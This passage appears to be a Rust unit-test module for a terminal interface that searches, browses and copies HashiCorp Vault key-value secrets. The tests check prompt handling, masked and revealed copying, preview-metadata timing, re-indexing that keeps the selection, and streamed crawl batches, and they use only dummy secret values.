        assert_eq!(app.browse.mount.as_deref(), Some("secrets"));
    }

    #[test]
    fn go_prompt_opens_pasted_paths_and_indexes_new_secrets() {
        let mut app = app();
        app.update(key(KeyCode::Esc));
        app.update(key(KeyCode::Char(':')));
        assert_eq!(app.prompt.as_ref().map(Input::value), Some(""));
        type_str(&mut app, "secrets/stg/payments");
        app.update(key(KeyCode::Enter));
        assert_eq!(app.mode, Mode::Browse);
        assert_eq!(app.browse.dir, "stg/payments/");

        app.update(Action::Paste(
            "vault kv get -mount=secrets new/one\n".into(),
        ));
        assert_eq!(
            app.prompt.as_ref().map(Input::value),
            Some("vault kv get -mount=secrets new/one")
        );
        let generation = read_generation(&app.update(key(KeyCode::Enter)));
        let effects = app.update(Action::Event(AppEvent::Secret {
            generation,
            entry: entry("new/one"),
            result: Ok(secret(&[("K", "v")])),
        }));
        assert!(matches!(effects.as_slice(), [Effect::SaveCache]));
        assert!(app.index.entries.contains(&entry("new/one")));

        app.update(key(KeyCode::Esc));
        app.update(Action::Paste("not a path at all".into()));
        app.update(key(KeyCode::Enter));
        assert!(app.flash.as_ref().unwrap().error);
    }

    #[test]
    fn paste_in_the_query_is_text() {
        let mut app = app();
        app.update(Action::Paste("stripe q".into()));
        assert_eq!(app.query.value(), "stripe q");
        assert!(!app.should_quit);
        assert!(app.prompt.is_none());
    }

    #[test]
    fn copy_command_url_and_fields() {
        let mut app = app();
        type_str(&mut app, "webhook");
        app.update(key(KeyCode::Esc));
        let copied = |effects: Vec<Effect>| match effects.as_slice() {
            [
                Effect::Copy {
                    value, sensitive, ..
                },
            ] => (value.expose_secret().to_owned(), *sensitive),
            other => panic!("unexpected {other:?}"),
        };
        assert_eq!(
            copied(app.update(key(KeyCode::Char('Y')))),
            (
                "vault kv get -mount=secrets prd/payments/stripe/webhook".into(),
                false
            )
        );
        assert_eq!(
            copied(app.update(key(KeyCode::Char('U')))).0,
            "https://v/ui/vault/secrets/secrets/kv/prd%2Fpayments%2Fstripe%2Fwebhook/details"
        );
        assert!(matches!(
            app.update(key(KeyCode::Char('o'))).as_slice(),
            [Effect::OpenUrl(_)]
        ));
        let generation = read_generation(&app.update(key(KeyCode::Enter)));
        app.update(Action::Event(AppEvent::Secret {
            generation,
            entry: entry("prd/payments/stripe/webhook"),
            result: Ok(secret(&[("A", "1"), ("B", "two words")])),
        }));
        assert_eq!(
            copied(app.update(key(KeyCode::Char('E')))),
            ("A=1\nB='two words'".into(), true)
        );
        app.update(key(KeyCode::Char('J')));
        assert_eq!(app.detail.as_ref().unwrap().view, Some(Format::Json));
        let masked = app.detail.as_ref().unwrap().document(false).unwrap();
        assert!(
            !masked.expose_secret().contains("two words"),
            "masked until revealed"
        );
        let (doc, sensitive) = copied(app.update(key(KeyCode::Char('c'))));
        assert!(sensitive);
        assert!(
            doc.contains("\"B\": \"two words\""),
            "copies real values: {doc}"
        );
        app.update(key(KeyCode::Char('Y')));
        assert_eq!(app.detail.as_ref().unwrap().view, Some(Format::Yaml));
        assert_eq!(
            copied(app.update(key(KeyCode::Char('c')))).0,
            "A: \"1\"\nB: two words"
        );
        app.update(key(KeyCode::Char('Y')));
        assert_eq!(
            app.detail.as_ref().unwrap().view,
            None,
            "again: back to the fields"
        );
        app.update(key(KeyCode::Char('J')));
        app.update(key(KeyCode::Esc));
        assert_eq!(app.mode, Mode::Detail, "esc leaves the view first");
        assert_eq!(app.detail.as_ref().unwrap().view, None);
    }

    #[test]
    fn preview_fetches_metadata_once_the_cursor_rests() {
        let mut app = app();
        type_str(&mut app, "stripe");
        app.update(key(KeyCode::Esc));
        let first = app.current_entry().unwrap();
        assert!(matches!(
            app.update(key(KeyCode::Char('v'))).as_slice(),
            [Effect::Send(Command::ReadMetadata(e))] if *e == first
        ));
        app.update(key(KeyCode::Char('j')));
        let second = app.current_entry().unwrap();
        let now = Instant::now();
        assert!(app.preview_fetch(now).is_empty(), "moving starts the delay");
        assert!(app.preview_fetch(now).is_empty(), "not due yet");
        assert!(matches!(
            app.preview_fetch(now + PREVIEW_DELAY).as_slice(),
            [Effect::Send(Command::ReadMetadata(e))] if *e == second
        ));
        assert!(
            app.preview_fetch(now + PREVIEW_DELAY * 2).is_empty(),
            "pending, not resent"
        );
        app.update(Action::Event(AppEvent::Metadata {
            entry: second.clone(),
            result: Ok(SecretMeta::default()),
        }));
        assert!(app.metadata.contains_key(&second));
        app.update(key(KeyCode::Char('v')));
        assert!(app.preview_entry().is_none());
    }

    /// Opens `prd/payments/stripe/webhook` and delivers its (version 3) contents.
    fn app_with_open_secret() -> App {
        let mut app = app();
        type_str(&mut app, "webhook");
        let generation = read_generation(&app.update(key(KeyCode::Enter)));
        app.update(Action::Event(AppEvent::Secret {
            generation,
            entry: entry("prd/payments/stripe/webhook"),
            result: Ok(secret(&[("A", "1")])),
        }));
        app
    }

    fn palette_labels(app: &App) -> Vec<String> {
        let palette = app.palette.as_ref().expect("palette is open");
        palette.items.iter().map(|i| i.label.clone()).collect()
    }

    #[test]
    fn palette_lists_each_command_once_on_an_open_secret() {
        let mut app = app_with_open_secret();
        app.update(ctrl('p'));
        let labels = palette_labels(&app);
        let copies = labels
            .iter()
            .filter(|l| *l == "Copy as vault command")
            .count();
        assert_eq!(copies, 1, "{labels:?}");
        assert!(labels.iter().any(|l| l == "Show as YAML"));
    }

    #[test]
    fn palette_refresh_rereads_the_open_secret_like_ctrl_r() {
        let mut app = app_with_open_secret();
        let effects = app.run_palette(PaletteCmd::Refresh);
        assert!(
            effects
                .iter()
                .any(|e| matches!(e, Effect::Send(Command::Crawl))),
            "{effects:?}"
        );
        assert!(
            effects
                .iter()
                .any(|e| matches!(e, Effect::Send(Command::ReadSecret { .. }))),
            "{effects:?}"
        );
        assert!(matches!(
            app.detail.as_ref().unwrap().state,
            DetailState::Loading
        ));
    }

    fn meta_at(version: u64) -> Result<SecretMeta, VaultError> {
        Ok(SecretMeta {
            current_version: Some(version),
            ..SecretMeta::default()
        })
    }

    #[test]
    fn any_successful_crawl_clears_cached_preview_metadata() {
        let mut app = app();
        app.metadata
            .insert(entry("prd/payments/stripe/api"), meta_at(1));
        finish_crawl_with(&mut app, sample_index());
        assert!(
            app.metadata.is_empty(),
            "a background crawl keeps stale versions"
        );
    }

    #[test]
    fn a_failed_crawl_keeps_cached_preview_metadata() {
        let mut app = app();
        app.metadata
            .insert(entry("prd/payments/stripe/api"), meta_at(1));
        app.crawl = CrawlState::Running(Progress::default());
        app.update(Action::Event(AppEvent::CrawlDone(Err(
            VaultError::Unauthenticated,
        ))));
        assert_eq!(app.metadata.len(), 1);
    }

    #[test]
    fn reading_a_newer_version_drops_the_stale_preview_metadata() {
        let mut app = app();
        let other = entry("prd/payments/stripe/api");
        app.metadata.insert(other.clone(), meta_at(1));
        let webhook = entry("prd/payments/stripe/webhook");
        app.metadata.insert(webhook.clone(), meta_at(2)); // the secret reads as v3
        type_str(&mut app, "webhook");
        let generation = read_generation(&app.update(key(KeyCode::Enter)));
        app.update(Action::Event(AppEvent::Secret {
            generation,
            entry: webhook.clone(),
            result: Ok(secret(&[("A", "1")])),
        }));
        assert!(!app.metadata.contains_key(&webhook));
        assert!(
            app.metadata.contains_key(&other),
            "other secrets are untouched"
        );
    }

    #[test]
    fn reading_the_same_version_keeps_the_preview_metadata() {
        let mut app = app();
        let webhook = entry("prd/payments/stripe/webhook");
        app.metadata.insert(webhook.clone(), meta_at(3));
        type_str(&mut app, "webhook");
        let generation = read_generation(&app.update(key(KeyCode::Enter)));
        app.update(Action::Event(AppEvent::Secret {
            generation,
            entry: webhook.clone(),
            result: Ok(secret(&[("A", "1")])),
        }));
        assert!(app.metadata.contains_key(&webhook));
    }

    #[test]
    fn refreshed_index_keeps_selection_and_reports_diff() {
        let mut app = app();
        type_str(&mut app, "api");
        app.update(key(KeyCode::Down));
        let selected = app.current_entry().unwrap();
        let mut index = sample_index();
        index.entries.insert(0, entry("aaa/new/api"));
        index
            .entries
            .retain(|e| e.path != "prd/payments/stripe/webhook");
        app.crawl = CrawlState::Running(Progress::default());
        let effects = app.update(Action::Event(AppEvent::CrawlDone(Ok(index))));
        assert!(matches!(effects.as_slice(), [Effect::SaveCache]));
        assert_eq!(app.current_entry().unwrap(), selected);
        assert_eq!(app.flash.as_ref().unwrap().text, "Index updated: +1 −1");
    }

    /// Searches "api" and selects the second hit, `stg/payments/stripe/api`.
    fn app_with_stg_api_selected() -> App {
        let mut app = app();
        type_str(&mut app, "api");
        app.update(key(KeyCode::Down));
        assert_eq!(app.current_entry(), Some(entry("stg/payments/stripe/api")));
        app
    }

    fn finish_crawl_with(app: &mut App, index: Index) {
        app.crawl = CrawlState::Running(Progress::default());
        app.update(Action::Event(AppEvent::CrawlDone(Ok(index))));
    }

    #[test]
    fn an_unchanged_recrawl_keeps_the_listings_and_says_nothing() {
        let mut app = app_with_stg_api_selected();
        let paths = app.paths.clone();
        let hits = app.hits.len();
        let mut index = sample_index();
        index.indexed_at = Some(SystemTime::now());
        finish_crawl_with(&mut app, index);
        assert_eq!(app.paths, paths);
        assert_eq!(app.hits.len(), hits);
        assert_eq!(app.current_entry(), Some(entry("stg/payments/stripe/api")));
        assert!(app.flash.is_none());
    }

    #[test]
    fn reindex_keeps_selection_when_an_entry_is_added_before_it() {
        let mut app = app_with_stg_api_selected();
        let mut index = sample_index();
        index.entries.insert(0, entry("aaa/new/api"));
        finish_crawl_with(&mut app, index);
        assert_eq!(app.current_entry(), Some(entry("stg/payments/stripe/api")));
    }

    #[test]
    fn reindex_keeps_selection_when_an_entry_is_removed_before_it() {
        let mut app = app();
        type_str(&mut app, "stripe");
        app.update(key(KeyCode::Down));
        app.update(key(KeyCode::Down));
        let selected = app.current_entry().unwrap();
        let mut index = sample_index();
        let first = app.index.entries[app.hits[0].idx].clone();
        index.entries.retain(|e| *e != first);
        finish_crawl_with(&mut app, index);
        assert_eq!(app.current_entry(), Some(selected));
    }

    #[test]
    fn reindex_stays_on_the_same_row_when_the_selected_secret_is_removed() {
        let mut app = app();
        type_str(&mut app, "stripe");
        app.update(key(KeyCode::Down));
        let mut index = sample_index();
        let selected = app.current_entry().unwrap();
        index.entries.retain(|e| *e != selected);
        finish_crawl_with(&mut app, index);
        assert_eq!(app.search_state.selected(), Some(1));
        let now = app.current_entry().unwrap();
        assert_ne!(now, selected);
        assert!(app.index.entries.contains(&now));
    }

    #[test]
    fn query_edits_still_reset_the_selection_to_the_top() {
        let mut app = app_with_stg_api_selected();
        type_str(&mut app, "x");
        app.update(key(KeyCode::Backspace));
        assert_eq!(app.search_state.selected(), Some(0));
    }

    #[test]
    fn adding_an_unindexed_secret_keeps_the_search_selection() {
        let mut app = app_with_stg_api_selected();
        let generation = read_generation(&app.go("secrets/aaa/new/api"));
        app.update(Action::Event(AppEvent::Secret {
            generation,
            entry: entry("aaa/new/api"),
            result: Ok(secret(&[("k", "v")])),
        }));
        assert!(app.index.entries.contains(&entry("aaa/new/api")));
        assert_eq!(
            app.selected_hit_entry(),
            Some(&entry("stg/payments/stripe/api"))
        );
    }

    #[test]
    fn removing_a_missing_secret_keeps_the_search_selection() {
        let mut app = app();
        type_str(&mut app, "stripe");
        // The webhook is entry 1; once entry 0 goes, entry 1 is another secret.
        let target = entry("prd/payments/stripe/webhook");
        while app.current_entry().as_ref() != Some(&target) {
            app.update(key(KeyCode::Down));
        }
        let generation = read_generation(&app.go("secrets/prd/payments/stripe/api"));
        app.update(Action::Event(AppEvent::Secret {
            generation,
            entry: entry("prd/payments/stripe/api"),
            result: Err(VaultError::NotFound),
        }));
        assert_eq!(app.index.entries.len(), 2);
        assert_eq!(app.selected_hit_entry(), Some(&target));
    }

    fn assert_paths_in_sync(app: &App) {
        assert_eq!(app.paths, app.index.full_paths());
        let fresh = Searcher::default().search(app.query.value(), &app.paths);
        assert_eq!(app.hits, fresh);
    }

    fn secret_event(app: &mut App, path: &str, result: Result<SecretData, VaultError>) {
        let generation = read_generation(&app.go(&format!("secrets/{path}")));
        app.update(Action::Event(AppEvent::Secret {
            generation,
            entry: entry(path),
            result,
        }));
    }

    #[test]
    fn single_edits_keep_paths_and_hits_equal_to_a_rebuild() {
        for query in ["", "stripe"] {
            let mut app = app();
            type_str(&mut app, query);
            for path in ["aaa/new/api", "stg/payments/stripe/zzz", "zzz/last"] {
                secret_event(&mut app, path, Ok(secret(&[("k", "v")])));
                assert!(app.index.entries.contains(&entry(path)));
                assert_paths_in_sync(&app);
            }
            for path in ["aaa/new/api", "zzz/last", "prd/payments/stripe/api"] {
                secret_event(&mut app, path, Err(VaultError::NotFound));
                assert!(!app.index.entries.contains(&entry(path)));
                assert_paths_in_sync(&app);
            }
        }
    }

    #[test]
    fn empty_query_selection_follows_its_secret_through_single_edits() {
        let mut app = app();
        app.update(key(KeyCode::Down));
        app.update(key(KeyCode::Down));
        let selected = app.current_entry().unwrap();
        secret_event(&mut app, "aaa/new/api", Ok(secret(&[("k", "v")])));
        assert_eq!(app.selected_hit_entry(), Some(&selected));
        let first = app.index.entries[0].clone();
        secret_event(&mut app, &first.path, Err(VaultError::NotFound));
        assert_eq!(app.selected_hit_entry(), Some(&selected));
    }

    #[test]
    fn empty_query_removing_the_selected_secret_stays_on_the_row() {
        let mut app = app();
        app.update(key(KeyCode::Down));
        let row = app.search_state.selected();
        let selected = app.selected_hit_entry().cloned().unwrap();
        secret_event(&mut app, &selected.path, Err(VaultError::NotFound));
        assert_eq!(app.search_state.selected(), row);
        assert_ne!(app.selected_hit_entry(), Some(&selected));
        assert_paths_in_sync(&app);
    }

    #[test]
    fn reindex_keeps_the_browse_selection() {
        let mut app = app();
        app.browse_to(&entry("stg/payments/stripe/api"));
        let mut index = sample_index();
        index.entries.push(entry("stg/payments/stripe/aaa"));
        index.entries.sort();
        finish_crawl_with(&mut app, index);
        assert_eq!(app.current_entry(), Some(entry("stg/payments/stripe/api")));
    }

    #[test]
    fn reindex_tells_a_directory_from_a_secret_of_the_same_name() {
        let mut app = app();
        let mut index = sample_index();
        index.entries.push(entry("stg/payments/stripe/api/old"));
        index.entries.sort();
        finish_crawl_with(&mut app, index);
        app.browse_to(&entry("stg/payments/stripe/api"));
        assert_eq!(app.current_entry(), Some(entry("stg/payments/stripe/api")));
        let mut index = (*app.index).clone();
        index.entries.push(entry("stg/payments/stripe/aaa"));
        index.entries.sort();
        finish_crawl_with(&mut app, index);
        assert_eq!(app.current_entry(), Some(entry("stg/payments/stripe/api")));
    }

    #[test]
    fn failed_crawl_keeps_the_index_and_cache() {
        let mut app = app();
        let before = app.index.entries.len();
        app.crawl = CrawlState::Running(Progress::default());
        let effects = app.update(Action::Event(AppEvent::CrawlDone(Err(
            VaultError::Transient {
                status: 503,
                message: "Vault is sealed".into(),
                retry_after: None,
            },
        ))));
        assert!(effects.is_empty(), "nothing saved: {effects:?}");
        assert_eq!(app.index.entries.len(), before);
        assert_eq!(
            app.flash.as_ref().unwrap().text,
            "Indexing failed: vault returned 503: Vault is sealed"
        );
    }

    #[test]
    fn auto_refresh_only_when_due_and_token_valid() {
        let mut app = app();
        app.last_crawl = Some(Instant::now());
        app.token = TokenState::Valid {
            name: "me".into(),
            expires_at: None,
        };
        assert!(app.update(Action::Tick).is_empty());
        app.last_crawl = Instant::now().checked_sub(Duration::from_secs(3600));
        assert!(matches!(
            app.update(Action::Tick).as_slice(),
            [Effect::Send(Command::Crawl)]
        ));
        app.crawl = CrawlState::Idle;
        app.last_crawl = Instant::now().checked_sub(Duration::from_secs(3600));
        app.token = TokenState::Invalid("expired".into());
        assert!(app.update(Action::Tick).is_empty());
    }

    #[test]
    fn an_idle_tick_asks_for_no_redraw() {
        let mut app = app();
        app.last_crawl = Some(Instant::now());
        assert!(app.update(Action::Tick).is_empty());
        assert!(!app.take_redraw());
    }

    #[test]
    fn a_tick_that_clears_the_flash_asks_for_a_redraw() {
        let mut app = app();
        app.last_crawl = Some(Instant::now());
        app.flash("hello", false);
        app.update(Action::Tick);
        assert!(!app.take_redraw(), "the flash is still showing");
        let long_ago = Instant::now().checked_sub(FLASH_FOR * 2).unwrap();
        app.flash.as_mut().unwrap().at = long_ago;
        app.update(Action::Tick);
        assert!(app.flash.is_none());
        assert!(app.take_redraw());
        assert!(!app.take_redraw(), "taking the flag clears it");
    }

    #[test]
    fn a_tick_that_fetches_the_preview_asks_for_a_redraw() {
        let mut app = app();
        app.last_crawl = Some(Instant::now());
        type_str(&mut app, "stripe");
        app.preview = true;
        let entry = app.current_entry().unwrap();
        let due = Instant::now().checked_sub(PREVIEW_DELAY).unwrap();
        app.hover = Some((entry.clone(), due));
        assert!(matches!(
            app.update(Action::Tick).as_slice(),
            [Effect::Send(Command::ReadMetadata(e))] if *e == entry
        ));
        assert!(app.take_redraw());
    }

    #[test]
    fn missing_token_is_kept_apart_from_a_rejected_one() {
        let mut app = app();
        let why = "VAULT_TOKEN and ~/.vault-token are used only for …".to_owned();
        app.update(Action::Event(AppEvent::Token(Err(VaultError::NoToken(
            why.clone(),
        )))));
        assert_eq!(app.token, TokenState::Missing(why.clone()));
        // The crawl then fails for the same reason; the explanation stays.
        app.crawl = CrawlState::Running(Progress::default());
        app.update(Action::Event(AppEvent::CrawlDone(Err(
            VaultError::NoToken(why.clone()),
        ))));
        assert_eq!(app.token, TokenState::Missing(why));
        assert_eq!(app.crawl, CrawlState::Idle);
    }

    #[test]
    fn palette_switch_profile() {
        let mut app = app();
        app.update(ctrl('p'));
        type_str(&mut app, "playground");
        assert!(matches!(
            app.update(key(KeyCode::Enter)).as_slice(),
            [Effect::SwitchProfile(1)]
        ));
        assert!(app.palette.is_none());
    }

    // ------------------------------------------------ streamed crawl batches

    fn first_crawl_app() -> App {
        let (app, effects) = App::new(
            vec!["staging".into()],
            0,
            "https://v".into(),
            Duration::from_secs(1800),
            None,
            false,
        );
        assert!(starts_crawling(&effects));
        app
    }

    fn batch(paths: &[&str]) -> Action {
        Action::Event(AppEvent::CrawlBatch(
            paths.iter().map(|p| entry(p)).collect(),
        ))
    }

    fn selected_path(app: &App) -> Option<String> {
        let hit = app.hits.get(app.search_state.selected()?)?;
        app.paths.get(hit.idx).cloned()
    }

    #[test]
    fn a_first_crawl_is_searchable_before_it_is_done() {
        let mut app = first_crawl_app();
        type_str(&mut app, "stripe");
        assert!(app.hits.is_empty());
        app.update(batch(&["prd/payments/stripe/api"]));
        assert_eq!(app.hits.len(), 1, "a batch must be searchable at once");
        assert_eq!(app.paths, ["secrets/prd/payments/stripe/api"]);
        app.update(batch(&[
            "prd/payments/stripe/webhook",
            "prd/payments/stripe/api",
        ]));
        assert_eq!(app.hits.len(), 2, "a repeated entry is not added twice");
        assert!(
            app.index.indexed_at.is_none(),
            "a partial index is not a finished one"
        );
    }

    #[test]
    fn the_final_result_replaces_the_streamed_entries() {
        let mut app = first_crawl_app();
        app.update(batch(&["gone/for/good"]));
        finish_crawl_with(&mut app, sample_index());
        assert_eq!(app.index.entries, sample_index().entries);
        assert_eq!(app.paths.len(), 3);
        assert!(app.index.indexed_at.is_some());
    }

    #[test]
    fn the_selection_stays_on_its_secret_as_batches_merge() {
        let mut app = first_crawl_app();
        type_str(&mut app, "api");
        app.update(batch(&["stg/payments/stripe/api", "stg/zzz/api"]));
        app.update(key(KeyCode::Down));
        let chosen = selected_path(&app).expect("a selected hit");
        // Entries that sort before and after the selected one arrive.
        app.update(batch(&["aaa/api", "prd/payments/stripe/api", "zzz/api"]));
        assert_eq!(selected_path(&app), Some(chosen));
    }

    #[test]
    fn a_batch_is_ignored_when_a_cached_index_exists() {
        let mut app = app();
        app.crawl = CrawlState::Running(Progress::default());
        let before = app.paths.clone();
        app.update(batch(&["brand/new/secret"]));
        assert_eq!(app.paths, before);
        assert_eq!(app.index.entries, sample_index().entries);
        // The final result still replaces the index as before.
        let mut fresh = sample_index();
        fresh.entries.push(entry("brand/new/secret"));
        fresh.entries.sort();
        finish_crawl_with(&mut app, fresh);
        assert_eq!(app.paths.len(), 4);
    }

    #[test]
    fn a_batch_that_arrives_after_the_crawl_ended_is_ignored() {
        let mut app = first_crawl_app();
        app.update(Action::Event(AppEvent::CrawlDone(Err(
            VaultError::Unauthenticated,
        ))));
        app.update(batch(&["late/arrival"]));
        assert!(app.paths.is_empty());
    }
}
